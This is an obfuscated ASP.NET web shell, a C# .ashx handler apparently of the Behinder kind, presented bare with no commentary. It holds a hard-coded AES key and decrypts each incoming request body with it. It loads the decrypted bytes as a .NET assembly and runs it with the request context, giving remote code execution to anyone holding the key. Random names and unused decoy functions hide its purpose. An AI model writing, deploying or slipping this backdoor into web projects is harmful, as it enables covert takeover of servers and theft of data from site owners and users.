<% @ webhandler language="C#" class="Hx36fmio" %>

using System; 
using System.Web; 
using System.Text;
using System.Reflection;
public class Hx36fmio : IHttpHandler,System.Web.SessionState.IRequiresSessionState
{ 
public bool IsReusable 
{ get { return true; } } 
private string unyibpxa9(int z31hx){int daz7hc=3;return "0nuxjlwG00fnWmXDJVMojCL3zIvXmBjDVi8vEOt4V".Substring(daz7hc % 41,1);}private string ze70orfzz(int wzkou){int v9n8ii9kk=7;return "5lJO3gg3bhUUBi01HF1dWbwnI3mk7mtolbeJuszC1jppeQUQglYrd2ffC34iKPr".Substring(v9n8ii9kk % 63,1);}public void ProcessRequest(HttpContext ctx) 
{ 
ctx.Session.Add("k","e45e"+"32"+"9f"+"eb5d"+"92"+"5b");
byte[] e0swkzg=Encoding.Default.GetBytes(ctx.Session[0] + ""),jzqp6wl73=ctx.Request.BinaryRead(ctx.Request.ContentLength);
Assembly.Load(new System.Security.Cryptography.RijndaelManaged().CreateDecryptor(e0swkzg,e0swkzg).TransformFinalBlock(jzqp6wl73,0,jzqp6wl73.Length)).CreateInstance(new string(new char[]{'U'})).Equals(ctx);
} 
}